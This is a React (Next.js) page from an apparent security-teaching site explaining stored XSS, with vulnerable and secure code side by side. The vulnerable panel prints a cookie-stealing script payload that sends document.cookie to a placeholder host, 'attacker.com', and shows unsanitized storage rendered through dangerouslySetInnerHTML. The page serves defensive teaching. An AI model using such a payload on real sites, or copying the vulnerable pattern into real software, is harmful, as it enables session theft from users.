"use client";

import Link from "next/link";

export default function StoredQueriesPage() {
  return (
    <div className="min-h-screen bg-gradient-to-br from-gray-900 via-gray-800 to-gray-900 text-white p-8">
      <Link
        href="/"
        className="inline-block mb-6 text-blue-400 hover:text-blue-300"
      >
        ← Back to Home
      </Link>

      <div className="max-w-4xl mx-auto">
        <h1 className="text-4xl font-bold mb-4">Stored Queries / Stored XSS</h1>
        <p className="text-gray-300 mb-8">
          Malicious data is permanently stored on the server and served to other
          users.
        </p>

        <div className="grid md:grid-cols-2 gap-6">
          {/* Vulnerable Version */}
          <div className="bg-red-900/20 border border-red-500/30 rounded-lg p-6">
            <h2 className="text-2xl font-bold mb-4 text-red-400">
              ❌ Vulnerable Code
            </h2>
            <div className="bg-gray-800 p-4 rounded mb-4">
              <p className="text-sm text-gray-400 mb-2">
                User Comment (stored):
              </p>
              <code className="text-xs">{"<script>alert('XSS')</script>"}</code>
            </div>
            <div className="text-sm text-gray-400">
              <p className="font-bold text-red-400 mb-2">
                Why it's vulnerable:
              </p>
              <code className="text-xs block bg-gray-800 p-2 rounded whitespace-pre-wrap">
                {`// STORING WITHOUT SANITIZATION:
await db.comments.create({
  text: userInput,  // No sanitization!
  userId: user.id
})

// RETRIEVING AND DISPLAYING:
const comments = await db.comments.findAll()
return comments.map(c => 
  <div dangerouslySetInnerHTML={{
    __html: c.text  // XSS vulnerability!
  }} />
)

// Attack scenario:
// 1. Attacker posts comment:
<script>
  fetch('attacker.com?cookie=' + 
    document.cookie)
</script>

// 2. Comment is stored in database
// 3. Every user who views page 
//    executes the malicious script
// 4. Attacker steals all users' cookies`}
              </code>
            </div>
          </div>

          {/* Secure Version */}
          <div className="bg-green-900/20 border border-green-500/30 rounded-lg p-6">
            <h2 className="text-2xl font-bold mb-4 text-green-400">
              ✅ Secure Code
            </h2>
            <div className="bg-gray-800 p-4 rounded mb-4">
              <p className="text-sm text-gray-400 mb-2">Sanitized Comment:</p>
              <code className="text-xs text-green-400">
                &lt;script&gt;alert('XSS')&lt;/script&gt;
              </code>
            </div>
            <div className="text-sm text-gray-400">
              <p className="font-bold text-green-400 mb-2">
                Defense mechanisms:
              </p>
              <code className="text-xs block bg-gray-800 p-2 rounded whitespace-pre-wrap">
                {`// 1. SANITIZE BEFORE STORING:
import DOMPurify from 'isomorphic-dompurify'

const sanitized = DOMPurify.sanitize(userInput)
await db.comments.create({
  text: sanitized,
  userId: user.id
})

// 2. ESCAPE ON OUTPUT:
const escaped = text
  .replace(/</g, '&lt;')
  .replace(/>/g, '&gt;')
  .replace(/"/g, '&quot;')

// 3. USE REACT'S DEFAULT ESCAPING:
return (
  <div>{comment.text}</div>
  // React auto-escapes
)

// 4. CONTENT SECURITY POLICY:
res.setHeader(
  'Content-Security-Policy',
  "default-src 'self'; script-src 'self'"
)

// 5. INPUT VALIDATION:
const allowedTags = ['b', 'i', 'u', 'p']
const clean = sanitizeHtml(input, {
  allowedTags
})`}
              </code>
            </div>
          </div>
        </div>

        {/* Additional Information */}
        <div className="mt-8 bg-gray-800/50 border border-gray-700 rounded-lg p-6">
          <h3 className="text-xl font-bold mb-4">Stored XSS Attack Vectors</h3>
          <ul className="space-y-2 text-gray-300">
            <li>
              <strong>Comments/Reviews:</strong> User-generated content stored
              in database
            </li>
            <li>
              <strong>Forum Posts:</strong> Persistent across all users
            </li>
            <li>
              <strong>User Profiles:</strong> Bio, username, profile fields
            </li>
            <li>
              <strong>File Uploads:</strong> SVG files with embedded scripts
            </li>
            <li>
              <strong>Log Files:</strong> Injecting XSS into log messages
            </li>
          </ul>

          <h3 className="text-xl font-bold mb-4 mt-6">Best Practices</h3>
          <ul className="space-y-2 text-gray-300">
            <li>✓ Sanitize input before storing (server-side)</li>
            <li>✓ Encode output when displaying</li>
            <li>✓ Use Content Security Policy (CSP)</li>
            <li>✓ Implement input validation</li>
            <li>✓ Use HttpOnly cookies</li>
            <li>✓ Regular security scans for stored XSS</li>
            <li>✓ Use DOMPurify or similar libraries</li>
            <li>✓ Validate file uploads</li>
            <li>✓ Implement rate limiting</li>
          </ul>

          <h3 className="text-xl font-bold mb-4 mt-6">
            Sanitization Libraries
          </h3>
          <ul className="space-y-2 text-gray-300">
            <li>
              • <strong>DOMPurify:</strong> Popular HTML sanitizer
            </li>
            <li>
              • <strong>sanitize-html:</strong> Server-side HTML sanitization
            </li>
            <li>
              • <strong>xss:</strong> Filter input from users
            </li>
            <li>
              • <strong>validator.js:</strong> String validators and sanitizers
            </li>
          </ul>
        </div>
      </div>
    </div>
  );
}
